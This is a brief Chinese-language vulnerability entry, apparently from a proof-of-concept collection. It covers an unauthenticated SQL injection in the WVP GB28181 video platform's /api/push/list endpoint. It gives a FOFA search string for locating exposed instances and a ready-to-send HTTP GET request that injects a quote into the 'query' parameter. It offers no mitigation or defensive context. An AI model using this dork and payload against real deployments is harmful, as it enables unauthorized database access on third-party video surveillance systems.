# WVP视频平台(国标28181)未授权SQL注入漏洞

WVP视频平台(国标28181)未授权接口/api/push/list存在SQL注入漏洞

## fofa

```yaml
body="国标28181"
```

## poc

```
GET /api/push/list?page=1&count=15&query=1'&pushing=&mediaServerId= HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate, br
Accept: */*
Connection: close
```

![image-20240723184213670](images/L9StK202407231842730.png)